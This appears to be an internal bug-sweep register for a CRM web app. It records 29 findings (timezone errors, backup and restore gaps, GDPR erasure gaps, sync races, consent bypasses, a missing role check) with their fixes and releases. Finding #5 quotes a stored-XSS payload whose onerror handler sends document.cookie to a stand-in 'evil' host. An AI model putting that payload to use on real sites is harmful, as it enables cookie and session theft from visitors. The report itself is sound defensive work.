# Full-app debug sweep — 2026-07-24

15 finder lenses × refute-first verification × dedupe/rank. **35 findings confirmed** from 46 candidates → 29 unique after dedupe. Every entry survived an adversarial refute pass. This file is the canonical register + fix plan.

**By severity:** P1: 4, P2: 8, P3: 17

## #1 [P1] Woo deleted-order reconcile falsely marks active orders 'deleted_remote' via Woo's TZ-shifted `after` filter (permanent silent revenue undercount)

**Where:** `src/lib/woo/sync.ts:540`  ·  red-green testable: True

**Root cause:** reconcileDeletedOrders lists REMOTE ids with `after: since.toISOString()` (unpadded) while LOCAL uses `gte(dateCreated, since)` with the identical UTC `since`. Woo shifts date filters by the store offset (+1h in BST), so the effective remote cutoff is ~since+1h while local includes everything >= since. Orders in that ~1h band land in `missing` and get status='deleted_remote' (line 561). getCheckpoint pads the modified_after path by LOOKBACK_MS but reconcile applies no such padding.

**Failure:** BST, since=2026-04-25T12:00Z. Active completed order O has date_created_gmt=2026-04-25T12:30Z, unmodified. LOCAL includes O; REMOTE `after` is shifted to ~13:00Z so O is excluded → O∈missing → status='deleted_remote'. O drops from every paid-status revenue/RFM/cohort query. O's date_modified predates all incremental checkpoints so modified_after never restores it → permanent, recurring daily for a fresh ~1h slice of ~90-day-old orders.

**Fix:** Pad the remote window wider than local: `const remoteSince = new Date(since.getTime() - LOOKBACK_MS); ... after: remoteSince.toISOString()` while keeping the local predicate at `gte(dateCreated, since)`. A wider remote set only removes false positives. Red-green: reconcile with a BST-band order present remotely but excluded by the shifted `after`, assert it is NOT marked deleted_remote.

## #2 [P1] Restore upserts only on the PK; a row colliding on a SECONDARY unique index aborts the whole untransacted restore mid-replay (half-restored DB during DR)

**Where:** `src/lib/backup/core.ts:585`  ·  red-green testable: True

**Root cause:** core.ts:565-585 sets keyCols=info.pk and onConflictDoUpdate targets PK cols only; conflictTarget (secondary unique index) is used only for PK-less tables (guarded by `if(!pk.length)` at :135). Tables like messages carry both a serial PK and a partial unique index (messages_inbound_external_uq). A partial-index 23505 is not caught by the (id) arbiter, and applyArchive (:384-392) wraps nothing in a transaction, so a throw leaves earlier tables committed and later tables never applied.

**Failure:** Backup captures messages id=100 external_id='SM_ABC'. GDPR erasure deletes it; a Twilio retry re-inserts id=250 with the same SID. Restoring the old backup: INSERT id=100 (id free) proceeds but violates messages_inbound_external_uq (held by id=250) → 23505 unhandled → restore aborts, leaving a half-restored database precisely during disaster recovery. Same class: calls_sid_uq, invoices_stripe_id_uq, tasks_google_idx, calendar_events_gevent_owner_uq.

**Fix:** Make restore resilient to secondary-unique collisions: for tables with a secondary unique index, pre-delete/upsert on that index before the PK insert; and/or catch 23505 per-chunk falling back to row-by-row onConflictDoNothing; and/or wrap each table's restore in its own try/catch so one conflicting table degrades to partial-with-warning rather than aborting all later tables.

## #3 [P1] GDPR erasure retains live-chat transcripts — channel='chat' messages orphaned, never deleted, yet erasure journals as complete

**Where:** `src/lib/compliance/gdpr.ts:184`  ·  red-green testable: True

**Root cause:** Anonymous widget messages are inserted with customer_key=NULL, channel='chat', session_id set, NULL from/to addrs and PII in body (chat.ts:60-67). gdprDelete deletes messages by customer_key (misses NULL) and sweeps by from_addr/to_addr (both NULL for chat), then deletes only the chat_sessions row (:184). session_id is a plain integer() with no FK cascade (messaging.ts:36,51), and linkChatSessionToCustomer never backfills messages.customer_key, so the PII message row survives forever.

**Failure:** Visitor gives jane@example.com in chat, types condition + address. gdprDelete('jane@example.com'): messages key-delete matches 0, email sweep matches 0, chat_sessions deletes session 42 only; the messages row with the PII body survives (now orphaned) but erasure returns/journals as complete — a §17 compliance breach.

**Fix:** Before deleting chat_sessions, delete their messages by session_id: DELETE FROM messages WHERE channel='chat' AND session_id IN (SELECT id FROM chat_sessions WHERE customer_key=$1 OR (customer_key IS NULL AND lower(visitor_email)=$1)), add count to out.messages. Optionally backfill messages.customer_key in linkChatSessionToCustomer. Red-green: insert a NULL-key channel='chat' message, assert 0 remain after gdprDelete.

## #4 [P1] Google Tasks completion-flip made in CRM is reverted by the PULL using a pre-PUSH stale snapshot (lost update + endless oscillation)

**Where:** `src/lib/gtasks/sync.ts:193`  ·  red-green testable: True

**Root cause:** gItems is fetched once (:100-109). PUSH patches Google to 'completed' (:170-174) but never updates gItems nor adds the id to mappedGoogleIds (that set only gets adoption/insert ids). PULL then reads `existing` fresh from DB (done) but `g` from the stale snapshot (needsAction), so :193 `gDone!==isDone(existing)` is true and :194-197 clobbers the task back to open/completedAt=null in the SAME run. The mappedGoogleIds guard is only in the else branch. Watermark advances, so runs oscillate period-2 forever with a wasted Google write each tick.

**Failure:** Task g1 (Google needsAction) marked DONE in CRM. Run: gItems snapshots needsAction; PUSH sets Google completed; PULL sees stale needsAction vs DB done → reverts CRM to open. Next run oscillates back. User's completion silently lost, never converges.

**Fix:** Track ids the PUSH just wrote in a `pushedGoogleIds` set at the patch site and skip the PULL existing-task clobber (:191-199) for those ids; or mutate the matching gItems entry to the post-push status so PULL sees authoritative state.

## #5 [P2] Stored XSS in on-site popups: staff-authored fields injected via innerHTML onto customers' public storefronts

**Where:** `src/app/api/track/embed/route.ts:153`  ·  red-green testable: True

**Root cause:** embed/route.ts:153-156 assigns p.title/p.body/p.ctaUrl/p.ctaText into box.innerHTML by string concatenation with no escaping and no javascript:-scheme check. Fields flow unescaped from listActivePopups→/api/track/popups to any keyed public storefront; createPopup/updatePopup only clean() (trim/slice, no sanitization). The sibling chat widget deliberately uses textContent — popups regressed from that safe pattern.

**Failure:** A manager+ user sets body="<img src=x onerror=fetch('https://evil/'+document.cookie)>". The snippet on the customer's public WordPress storefront assigns it to innerHTML; the img onerror fires on insertion, executing arbitrary JS in every site visitor's browser — persistent XSS on a third-party public property (cookie/session theft, redirect, defacement). ctaUrl can also inject javascript:.

**Fix:** Build h3/p/a elements and set .textContent instead of innerHTML; set the CTA href only after validating scheme (allow http/https/mailto/tel, reject javascript:). Belt-and-braces escape/sanitize on write in createPopup/updatePopup. Mirror widget/embed/route.ts.

## #6 [P2] Omnisend segment push fires custom events for CRM 'Do not contact' members, bypassing the global opt-out (consent/charter)

**Where:** `src/lib/omnisend/push.ts:297`  ·  red-green testable: True

**Root cause:** loadMembers (:190-214) selects segment members joined to customer_metrics with NO consent filter, and materializeSegment builds membership from criteria only (no DNC exclusion). push.ts:297-299 calls fireEvent(m.email, seg.pushEvent) for every newly-added member with no canContact/DNC check, POSTing to Omnisend /events — a live automation trigger. The web-push sibling filters DNC in SQL; this path does not, defeating the CRM's global kill-switch that SMS/call/campaigns all honor.

**Failure:** Customer texts STOP → gets 'Do not contact' but stays email-subscribed in Omnisend, still meets a dynamic segment's criteria. On next pushSegment they're in toAdd → fireEvent → Omnisend triggers the automation → they receive a marketing email despite the CRM opt-out.

**Fix:** Expose a doNotContact flag in loadMembers (NOT EXISTS on customer_tags for 'Do not contact') and skip fireEvent for DNC members at :297; cleanest is to exclude DNC members from the pushed audience entirely so they are neither tagged nor event-triggered.

## #7 [P2] gcal CRM→Google PUSH insert has no pending-marker and no per-user lock — crash or concurrent run duplicates the event in both Google and the CRM

**Where:** `src/lib/gcal/sync.ts:181`  ·  red-green testable: True

**Root cause:** sync.ts:181-183 does insertEvent then a SEPARATE db.update({googleEventId}) with no durable marker between them (unlike gtasks' pending:<id>), insertEvent supplies no client id (not idempotent), the toPush select filters source='crm' with no googleEventId predicate, and neither caller (cron:144, connectors/gcal/sync:17) takes a lock. PULL then re-imports orphaned Google ids as new source='google' rows.

**Failure:** CRASH: a run is killed (or the db.update throws) between insertEvent creating G and saving its id; crm row stays null, next PULL imports G as a new google row and PUSH re-inserts G2 → duplicate in both systems, permanent. CONCURRENCY: cron + 'Sync now' overlap; both PUSH loops select the null-id row and both insertEvent → two Google events, one orphaned.

**Fix:** Mirror the gtasks pending-marker: write `pending:<rowId>` to googleEventId before insertEvent and adopt an orphan (iCalUID or summary+start) on the next run instead of re-inserting; make PULL treat pending markers as non-matching. Additionally wrap syncUserCalendar in withDbLock(`gcal-sync:${userId}`).

*(reported by: sync#6, races#18, crashrec#30)*

## #8 [P2] Three paid AI routes lack aiRateLimit — unbounded gateway/token spend from any authenticated user (plan-my-day, call-analyze, insights-narrative)

**Where:** `src/app/api/dashboard/plan/route.ts:12`  ·  red-green testable: True

**Root cause:** dashboard/plan (requireUser only), calls/[id]/analyze:22 (role+plugin gates, no limiter), and insights/narrative (?refresh=1 bypasses the 30-min cache) each invoke aiComplete over large contexts with no aiRateLimit and no proxy-level limiter — the sole omissions among ~15 AI routes that all wrap aiRateLimit. ai-rate.ts documents this exact hazard.

**Failure:** Any authenticated user scripts POST /api/dashboard/plan (or /calls/{id}/analyze over a ~9k-char transcript, or GET /api/insights/narrative?refresh=1) in a tight loop, or a stuck client retries. Each request triggers a fresh paid LLM call with no 429 ceiling, burning the gateway token budget unbounded.

**Fix:** Add `const limited = await aiRateLimit(user.id, "<key>", N); if (limited) return limited;` at the top of each handler (small N for call-analyze given the payload; on the narrative route only on the cache-miss/refresh branch), mirroring the 15 sibling routes.

*(reported by: ai#27, ai#28, ai#29)*

## #9 [P2] SAR export omits call transcript + AI summary/sentiment/action-items that erasure deletes (export⊊erasure asymmetry)

**Where:** `src/lib/compliance/gdpr.ts:108`  ·  red-green testable: True

**Root cause:** gdprExport's calls SELECT returns only metadata (id, direction, numbers, status, duration, recording_url, created_at), omitting transcript + aiSummary/aiSentiment/aiActionItems/aiFollowUp that the schema holds. gdprDelete (:164/:196) deletes the whole calls row including those columns, breaking the file's own §15⇔§17 parity invariant.

**Failure:** A customer with a transcribed, AI-analyzed call runs a SAR: the returned calls array has no transcript/AI content. Erasure later deletes exactly that verbatim transcript + AI-derived personal data — held and erased but never disclosed under access.

**Fix:** Extend the calls SELECT at :108 to include transcript, transcript_sid, transcript_status, ai_status, ai_summary, ai_sentiment, ai_action_items, ai_follow_up, ai_at, ai_model. Add a test inserting a call with transcript+aiSummary and asserting they appear in bundle.calls[0].

## #10 [P2] Incremental backup watermark permanently loses a row mutated during a multi-page keyset dump (each page is a separate snapshot)

**Where:** `src/lib/backup/core.ts:249`  ·  red-green testable: True

**Root cause:** dumpTable pages via keyset over neon-http; the page loop (:246-259) is not one transaction, so each page is a separate MVCC snapshot. rowWatermark stores strict-max updated_at over captured rows and is filtered with strict gt() next run. A row already passed by the cursor whose updated_at is bumped mid-dump can't be revisited, yet a later page (later snapshot) can capture a higher updated_at that pushes finalMax past the bumped value.

**Failure:** messages id=1200 sits on an early page; after the cursor passes it a webhook bumps its updated_at to T1. A later page captures id=5000 at T2>T1 → finalMax=T2. Next incremental filters >T2, so id=1200 is never re-dumped until the next weekly FULL; restoring the chain reverts id=1200 to its pre-update state.

**Fix:** Cap each table's stored watermark at the dump START time: capture SELECT now() at buildArchive start and set watermark=min(rowWatermark, dumpStartIso), so any row mutated after dump start is re-caught next incremental (upsert makes the overlap harmless).

## #11 [P2] Company 360 insights select members by exact `company=$1` while the header aggregates case-insensitively — money panels are a strict subset of the header

**Where:** `src/lib/crm/companies.ts:217`  ·  red-green testable: True

**Root cause:** getCompany matches members with `lower(trim(cc.company))=lower(trim($1))` and returns canonical=MAX(cc.company) (one spelling). The page passes that canonical to getCompanyInsights, whose MEMBERS subquery uses exact `WHERE company=$1` (:217), feeding revenueByMonth/topProducts/brandMix/predictedClv. Company strings are free-text billing values only trimmed (never case-folded) unless an admin ran renameCompany, so case-spellings coexist.

**Failure:** 'Acme Ltd' (£48k, 4 contacts) + 'acme ltd' (£2k, 1 contact), no dedup. Open /companies/Acme Ltd: header sums all → £50k/5 members; canonical=MAX picks one spelling; insights match only that spelling → revenue/CLV/products/brand panels reflect ~£2k (or £48k). Same page, contradictory understated rollups.

**Fix:** Change :217 to `WHERE lower(trim(company))=lower(trim($1))` so MEMBERS equals the header's set. Optionally case-fold the deals.company_name (:295) and notes entity_id (:291) feeds. Red-green: two case-spellings with metrics+orders, assert sum(revenueByMonth) equals header totalSpent.

*(reported by: money#1, sql#20)*

## #12 [P2] Automation 'sends by day' chart buckets by UTC date (`::date` cast), not Europe/London — off-by-one day during BST

**Where:** `src/lib/automation/stats.ts:178`  ·  red-green testable: True

**Root cause:** stats.ts:178 buckets with `to_char(coalesce(sent_at,created_at)::date,'YYYY-MM-DD')`; the ::date cast of a timestamptz uses the session TZ (UTC in prod/tests). Every peer surface uses `AT TIME ZONE 'Europe/London'`; this is the lone un-migrated bucket.

**Failure:** BST: a send at 2026-07-15T23:30Z (=Jul-16 00:30 London) casts to Jul-15, crediting the /automation overview chart to the wrong day. All sends/failures in the 23:00–24:00 UTC hour are mis-dated one day early for ~7 BST months, disagreeing with London-bucketed dashboards.

**Fix:** Replace `coalesce(sent_at,created_at)::date` with `(coalesce(sent_at,created_at) AT TIME ZONE 'Europe/London')::date` inside the to_char. Red-green: sent_at='2026-07-15T23:30Z' on UTC-pinned PGlite, assert bucket '2026-07-16'.

## #13 [P3] Inbox send: email consent checked against customerKey but delivery goes to a separately-typed `to`, allowing an unsubscribe bypass

**Where:** `src/app/api/inbox/send/route.ts:78`  ·  red-green testable: True

**Root cause:** resolveConsentKey short-circuits `if (customerKey) return customerKey`, so the consent subject is customerKey; but delivery resolves `to = to || customerKey` (:101) and deliver.ts does no recipient consent re-check, with no check that `to` belongs to `customerKey`.

**Failure:** Staff POST {channel:email, customerKey:alice (subscribed), to:bob (unsubscribed), ...}. Consent gate evaluates alice → OK; email delivered to the unsubscribed bob. Requires a crafted request but the passthrough schema + authenticated staff makes it reachable.

**Fix:** When customerKey and a distinct `to` are both present, also canContact(consentKeyForEmail(to)/consentKeyForPhone(to)) after `to` is finalized and 403 if the delivered address is blocked.

## #14 [P3] Automation/campaign send records the messages row AFTER the provider call — a real send can be reaped as 'failed' with no timeline row and uncounted by frequency cap

**Where:** `src/lib/automation/engine.ts:442`  ·  red-green testable: True

**Root cause:** defaultDeps.send calls sendEmail/sendToCustomer (:437/439) THEN inserts messages (:442) THEN audits (:457) — provider-first, no durable-first write, no local try/catch. If the insert throws after the provider succeeded, the outer catch only sets lastError/wakeAt; the claim stays 'approved' and recoverStaleActions flips it to 'failed'/'interrupted'. Frequency cap counts only status='sent' rows. Campaign engine mirrors this via its catch (campaigns/engine.ts:153-165).

**Failure:** autoSend email step: sendEmail returns ok (customer receives it), then the cron budget kills the invocation before the messages insert commits. No timeline row, no audit; the action is reaped to 'failed', and the real send is never counted toward the project frequency cap.

**Fix:** Adopt deliverOutbound's durable-first pattern: insert messages as status='queued' before the provider call, promote to 'sent'/'failed' after; the queued row survives interruption and the reaper reconciles against it. Apply to both engines.

## #15 [P3] Approve-vs-edit race in approveAction sends stale pre-edit content while the edit reports success

**Where:** `src/lib/automation/store.ts:487`  ·  red-green testable: True

**Root cause:** approveAction captures payload from a pre-claim getAction read (:487); the atomic claim (:478-484) sets only status/approvedBy/claimedAt and never re-reads payload. editAction updates payload but keeps status='pending_approval', so an edit landing between approve's read and claim still lets the claim match while approve sends the OLD payload. neon-http autocommits with no wrapping transaction.

**Failure:** Manager A clicks Approve (reads OLD body); Manager B edits to NEW body (status unchanged, returns ok). Approve's claim still matches and sends OLD; customer gets un-edited content; automation_actions.payload=NEW but delivered messages.body=OLD — audit disagrees with what was sent.

**Fix:** Return payload from the claim: `.returning({id, payload})` and use claimed[0].payload for subject/body instead of the pre-claim read, capturing whatever was committed at claim time.

## #16 [P3] Frequency-cap slot consumed before recipient resolution — a no-recipient enrollment wrongly caps a deliverable send on another channel

**Where:** `src/lib/automation/engine.ts:308`  ·  red-green testable: True

**Root cause:** advanceEnrollment calls checkFrequencyCap (:308) which increments the shared per-tick counts map BEFORE resolveRecipient (:313); the no_recipient guard aborts the send without rolling back the consumed slot. The counts map is keyed by customerKey and shared across ALL automations in the tick.

**Failure:** maxSends=1. Customer C (phone, no email) is due in automation A (email) then B (sms) in one tick. A: cap ok → counts[C]=1 → resolveRecipient(email)=null → skipped no_recipient (nothing sent). B: cap sees 1>=1 → skipped frequency_capped, cursor advanced. C receives 0; the deliverable SMS is permanently suppressed by a phantom email.

**Fix:** Move the cap check to AFTER the no_recipient guard (keeping consent first), or split buildCapChecker into a read-only peek and a commit that increments only on a send with a recipient.

## #17 [P3] Automation unsubscribe recording is a non-atomic check-then-act — concurrent hits duplicate the audit row and activity note

**Where:** `src/lib/automation/engagement.ts:74`  ·  red-green testable: False

**Root cause:** engagement.ts:71 reads `already` via a SELECT, writes the tag via idempotent INSERT..ON CONFLICT DO NOTHING, then gates logEvent+audit+createNote on the pre-write `if(!already)` — no transaction/lock spanning read and write. On neon-http two concurrent invocations both read already=false and both run the side effects. audit/createNote have no dedup. Campaign path uses an atomic firstTouch compare-and-set; automation lacks it.

**Failure:** A mailbox one-click POST and the /unsubscribe button click arrive near-simultaneously for the same token; both pass the guard → duplicate consent.opt_out audit row and duplicate 'Unsubscribed' contact note. Consent state stays correct (idempotent tag).

**Fix:** Gate side effects on the atomic tag insert: make addSystemTag report whether THIS call inserted (INSERT..ON CONFLICT DO NOTHING RETURNING id); only the winner runs logEvent+audit+createNote.

## #18 [P3] Google Tasks crash-reconcile fingerprint map collides duplicate-fingerprint orphans, re-importing one as a new CRM task

**Where:** `src/lib/gtasks/sync.ts:125`  ·  red-green testable: True

**Root cause:** unmappedByFp is a Map<string,GTask> keyed by fingerprint(title, 10-char due) built with .set(), so two orphans sharing title+due collapse (last wins). The overwritten orphan is never added to mappedGoogleIds; PULL then inserts it as a brand-new CRM task. Fault-isolation catch lets two orphans accumulate in one run.

**Failure:** Two CRM tasks both 'Call Bob' due 2026-08-01, both left pending with orphans g1/g2. A adopts g2; B finds the map empty and inserts g-new3; g1 is abandoned and PULL imports it as a spurious third 'Call Bob' plus an extra Google task.

**Fix:** Make the adoption pool a multimap Map<string,GTask[]> (push per fingerprint), and shift()/pop() one orphan per adoption so each orphan is adopted at most once and none are dropped.

## #19 [P3] touch_updated_at stamps updated_at = transaction-start time, so a write committed after a backup's read but bearing an earlier now() is skipped forever by the strict gt watermark

**Where:** `src/lib/backup/core.ts:233`  ·  red-green testable: True

**Root cause:** The trigger uses now()=transaction_timestamp(). Incremental watermark is strict gt with no hold-back/safety-lag. A slow single-statement bulk UPDATE (merge/dedup) stamps rows with its start time but commits seconds later; a concurrent fast write advances the stored watermark past that start, so the slow statement's rows are filtered out of all later incrementals until the next weekly FULL.

**Failure:** Merge UPDATE starts t0 (rows stamped t0), takes 3s. At t0.5 a webhook updates contact C (t0.5). Backup reads at t1, stores watermark=t0.5. Merge commits at t0+3s (rows carry t0<t0.5). Later incrementals filter >t0.5 and omit the merged rows; restoring the incremental chain resurrects pre-merge folded_ck.

**Fix:** Apply a watermark hold-back (max(updated_at) minus a safety lag larger than the longest single-statement duration, or clamp to oldest in-flight xact_start via pg_stat_activity), mirroring the gcal/gtasks fix; restore is upsert-idempotent so re-dumping the tail is harmless.

## #20 [P3] Code backup silently truncates at per-file/total size caps and never surfaces what it dropped — a 'done' backup can be missing all of src/

**Where:** `src/lib/backup/code.ts:79`  ·  red-green testable: True

**Root cause:** collectSourceFiles increments a local `skipped` counter on files over MAX_FILE_BYTES (8MB) or over the 150MB total budget and returns {files,totalBytes,skipped}, but runCodeBackup destructures only {files}. The run is recorded status='done' with fileCount=files.length; CodeBackupRun has no truncation field and the checksum is computed over the truncated archive. readdir walk order puts public/ before src/.

**Failure:** An operator commits 150MB of media under public/; the budget is exhausted before src/, so every src file is silently skipped. The run reports 'done' with a partial count and verifies clean on download; on restore the entire application source is missing.

**Fix:** Thread {files,totalBytes,skipped} through runCodeBackup, add skippedCount/truncated fields to CodeBackupRun, and mark status 'partial' (or raise BackupError when a whitelisted dir like src/ is dropped entirely) when skipped>0.

## #21 [P3] Company 360 AOV divides paid net spend by all-status order count (includes cancelled/failed/deleted_remote)

**Where:** `src/app/companies/[...name]/page.tsx:74`  ·  red-green testable: True

**Root cause:** page.tsx:74 computes aov=Number(totalSpent)/company.orders where orders=SUM(cm.orders_count). In recompute, total_spent sums only paid_orders (ex-VAT, refund-netted) while orders_count=COALESCE(orders_all, paid_orders_count) counts ALL woo_orders rows regardless of status. getCompany exposes no paid-orders count. The correct per-customer aov uses total_spent/paid_orders_count.

**Failure:** 10 paid orders £10,000 + 5 cancelled/failed/deleted → total_spent £10,000, orders_count 15 → AOV shows £667 instead of £1,000. Any company with a non-paid order shows an understated AOV.

**Fix:** Add COALESCE(SUM(cm.paid_orders_count),0)::int AS paidOrders to getCompany and compute aov = paidOrders>0 ? totalSpent/paidOrders : null, matching customer_metrics.aov.

## #22 [P3] trackingStats reports tracking-event ROW count as 'Linked to a customer' instead of distinct customers

**Where:** `src/lib/crm/tracking.ts:252`  ·  red-green testable: True

**Root cause:** trackingStats() uses `count(customer_key)::int identified`, counting every non-null-key row; the sibling getTrackingAnalytics().identified correctly uses count(distinct customer_key). storeEvent inserts one row per event and back-fills the key onto prior rows, so an identified customer with N events yields N non-null-key rows.

**Failure:** 50 identified customers × ~30 events = 1500 rows → the Settings→Tracking 'Linked to a customer' tile shows 1500 instead of 50, beside a correct distinct-based Visitors tile.

**Fix:** Change :252 to `count(distinct customer_key)::int identified`.

## #23 [P3] Customer 360 'clinic mates' / possible-duplicates use exact `cc.company=`, missing colleagues stored under different casing of the same firm

**Where:** `src/lib/crm/customer-profile.ts:463`  ·  red-green testable: True

**Root cause:** clinicMates (:463) and possibleDuplicates (:489) compare company with exact case-sensitive `=`, while dedup.ts normalizeCompanyName treats case-variants as the same firm. Company is stored raw (clean/trim only) until a manual dedup rename, so case-variant strings coexist.

**Failure:** Contact A 'acme ltd', colleague B 'Acme Ltd' same surname. Opening A's Customer 360: `'Acme Ltd'='acme ltd'` false → B dropped from same-clinic contacts and from duplicate detection, the opposite of what the Deduplication page flags as one firm.

**Fix:** Make both comparisons case-insensitive (`lower(cc.company)=lower(...)`); to fully match normalizeCompanyName's suffix-stripping, share a SQL expression or a normalized column.

## #24 [P3] conversation_states / conversation_reads are erased but never disclosed in the SAR export

**Where:** `src/lib/compliance/gdpr.ts:207`  ·  red-green testable: True

**Root cause:** gdprDelete deletes conversation_states + conversation_reads (:207-210, WHERE kind='customer' AND ref_key=key) but gdprExport returns no key for them; the parity test uses a hardcoded key list that omits both. Breaks the file's SAR⇔erasure invariant.

**Failure:** A customer with an assigned/done conversation (conversation_states) and staff read watermarks runs a SAR: the bundle omits both tables, yet erasure deletes those rows — export discloses strictly less than erasure removes.

**Fix:** Add conversationState + conversationReads queries to gdprExport mirroring the delete predicate, and extend the parity test's key list.

## #25 [P3] Contact priority rail computes today/overdue task boundary in server-local (UTC) time, not London

**Where:** `src/app/contacts/[key]/page.tsx:207`  ·  red-green testable: True

**Root cause:** page.tsx:207-211 sets startOfDay via new Date();setHours(0,0,0,0) = UTC midnight on Vercel; during BST UTC-00:00 = London-01:00, shifting the overdue/today boundary +1h. Deviates from the London-pinned helpers in time-sql.ts used by task-badge/dashboard.

**Failure:** BST: a task due today 00:30 London (=UTC 23:30 D-1) is counted OVERDUE; a task due tomorrow 00:30 London is counted TODAY. Any open task with due_at in the 00:00–00:59 London window is misbucketed vs the London-pinned app-shell badge.

**Fix:** Compute the boundary in Europe/London using londonDayStart/londonDayAfter (derive current London date via Intl.DateTimeFormat) instead of setHours + startOfDay+86_400_000.

## #26 [P3] Deals 'Won this quarter' quarter boundary uses server-local (UTC) date components — wrong quarter for the first BST hour

**Where:** `src/app/deals/page.tsx:38`  ·  red-green testable: True

**Root cause:** quarterStart() uses new Date(now.getFullYear(), Math.floor(now.getMonth()/3)*3, 1) — server-local = UTC on Vercel. Q2 (Apr 1) and Q3 (Jul 1) begin during BST, so UTC vs London quarter disagree for the first BST hour. The same file already uses londonDayStart/londonDayAfter for its created-date window; quarterStart was missed.

**Failure:** At London 2026-07-01 00:30 BST the KPI sums Q2 instead of Q3 (~1h window); persistently, a deal converted 2026-07-01 00:30 London (=Jun-30 23:30Z) is excluded from the Q3 KPI for the whole quarter.

**Fix:** Derive London year/month via Intl.DateTimeFormat, compute quarter-start month, and resolve the London-midnight instant with londonDayStart(`${y}-${qm}-01`).

## #27 [P3] getCompanyInsights and riskHealth cache near-empty customer_metrics zeros mid-recompute (no isRecomputeRunning shield)

**Where:** `src/lib/crm/companies.ts:212`  ·  red-green testable: True

**Root cause:** getCompanyInsights (companies.ts:212, 180s) and riskHealth (pulse.ts:317, 60s) both read customer_metrics/customer_product_stats without an isRecomputeRunning() shield. recompute non-transactionally DELETEs the woo customer base and repopulates later, so a read during that window returns zeros and caches them. The sibling segment readers shield this exact scenario, and an in-flight write landing after the finally-bust can persist zeros for the full TTL.

**Failure:** Recompute mid-run: opening a Company-360 page caches predictedClv='0'/empty products for up to 180s; opening the home dashboard caches dueReorder=0/atRiskVip=0 for up to 60s — self-inconsistent with the corrected DB.

**Fix:** Mirror listSegments: when isRecomputeRunning() is true, bypass the cache (compute-through ttl 0 or serve last-known) and do not writeRaw, so a near-empty base never poisons company:insights or pulse:risk.

*(reported by: cache#15, cache#16)*

## #28 [P3] Messages never bust the company cache — Company-360 activity feed stale up to 180s

**Where:** `src/lib/audit.ts:14`  ·  red-green testable: False

**Root cause:** company:insights is cached 180s and its feed unions messages, but bustCache('company') is only reachable from audit entities in COMPANY_FEED_ENTITIES (which excludes 'message'), woo sync, and recompute. Rep manual sends (audit entity 'message'), inbound replies (no bust/no audit), and campaign sends (no audit) leave the warm entry stale.

**Failure:** A rep opens Company-360 for Acme (warms cache); an Acme contact replies via SMS/Telegram or the rep sends an SMS; reloading shows the feed missing the new message for up to 180s, across all instances in prod (Redis).

**Fix:** Call bustCache('company') after successful inserts in messaging/deliver.ts (deliverOutbound) and messaging/inbound.ts (mailbox_id NULL with resolved customer_key), rather than relying on COMPANY_FEED_ENTITIES.

## #29 [P3] segments/generate uses bare requireUser, letting the support role bypass the salesUp gate every sibling segment route enforces

**Where:** `src/app/api/segments/generate/route.ts:26`  ·  red-green testable: True

**Root cause:** route.ts:26 gates with requireUser() (no role assertion) while all sibling segment routes gate ROLE_SETS.salesUp (which excludes support, rank 1). generateSegment + previewCount run and return a live customer count, and support is otherwise 403'd on /api/segments/preview for the same capability.

**Failure:** A support user POSTs a description to /api/segments/generate → 200 with a live count of matching customers (and AI budget consumed) instead of 403.

**Fix:** Replace requireUser() with requireRole(...ROLE_SETS.salesUp); the thrown AuthError(403) is already handled by handleApiError.

## Coverage gaps (follow-up)

This sweep concentrated on Woo sync, Google connectors, GDPR, backup/restore, caching, company/customer analytics, and AI-route rate limiting. Likely UNDER-COVERED subsystems that deserve a follow-up pass:

1. AUTHZ / route-gating breadth — only one RBAC gap (segments/generate) surfaced despite MEMORY noting a prior 58-file crm-role API lockout. A systematic route-auth-matrix audit (requireUser vs requireRole across ALL /api routes, plugin gates, and proxy.ts anonymous allowlist correctness) is warranted; the single finding suggests the lens was shallow.

2. WEBHOOK security & idempotency — Twilio/Telegram/Stripe/SuperPayments signature verification, replay/idempotency keys, and the 5xx-retry semantics were not probed this round (only referenced as previously-fixed). Given the restore finding hinges on webhook SID re-insertion, webhook dedup keys deserve direct review.

3. MONEY MATH beyond display re-derivations — refund netting, VAT inc/ex boundaries, RFM/NTILE tie-handling, cohort_month math, and net-profit computations (all cited historically) got only the AOV/company-rollup display bugs this time. The core recompute arithmetic was not adversarially re-verified.

4. MULTI-TENANT ISOLATION (org_id/project_id/RLS) — the known-deprioritized but unbuilt RLS/scoping gap (recompute wipes all projects, Woo global PKs) is invisible to a single-tenant sweep and remains a hard blocker before tenant #2; no finding touched it.

5. MCP server & agent surface — read-only enforcement, personal-key attribution, and the /api/mcp and /api/agent gates were not exercised.

6. FRONTEND XSS beyond popups — the stored-XSS lens found the popup regression; sibling injection surfaces (email HTML preview sandbox, landing-page/GrapesJS render, campaign template rendering) were not swept for the same innerHTML pattern.

7. NON-AI rate limiting & abuse — public endpoints (/api/track, /api/public/landing/submit, /api/errors/report, presence) for spoofing/flooding got no attention; only the AI-token-budget angle was covered.

8. IMAP / email polling & campaign batching — poison handling, UIDVALIDITY dedup, budget/LRU fairness, and campaign batch-overrun were referenced as fixed but not re-verified against the current code.

9. gcal/gtasks READ path & watermark/sync-token loss on the PULL side — this sweep found PUSH-insert duplication; the incremental token rotation, poison-skip, and watermark hold-back on the PULL were not independently re-checked.

10. Concurrency across the automation/campaign engines beyond the two races found — cursor advancement, claimed_at reaper edge cases, and enrollment double-processing under overlapping cron ticks merit a dedicated race lens.

---

## Disposition — fix wave 2026-07-24 (v0.5.131–139)

**26 of 29 findings fixed and shipped**, 1 dropped as not-a-bug, 2 deferred with reasoning (plus #17). Each release was red-green tested where behavioral and passed the full gate (lint / full suite / build / torsor guard / typecheck-last).

| Release | Findings |
|---------|----------|
| v0.5.131 | #1 Woo reconcile TZ-shift revenue undercount (remote window padded by LOOKBACK_MS) |
| v0.5.132 | #3 chat-transcript erasure + #9 SAR call-insights + #24 conversation-state disclosure |
| v0.5.133 | #2 restore secondary-unique resilience (row-by-row + per-table isolation) |
| v0.5.134 | #4 gtasks completion oscillation + #18 duplicate-fingerprint orphan |
| v0.5.135 | #5 popup stored-XSS (textContent + CTA scheme) + #29 segments/generate salesUp gate |
| v0.5.136 | #6 Omnisend DNC event gate + #13 inbox dual-recipient consent |
| v0.5.137 | #7 gcal deterministic-id idempotent push + #8 three AI-route rate limits |
| v0.5.138 | #11 + #23 case-insensitive company match, #21 paid-orders AOV, #22 distinct tracking, #27 recompute shield; #12/#25/#26 London day/quarter boundaries |
| v0.5.139 | #14 row-first automation send, #15 fresh approve payload, #20 code-backup skip surfacing, #28 message→company cache bust |

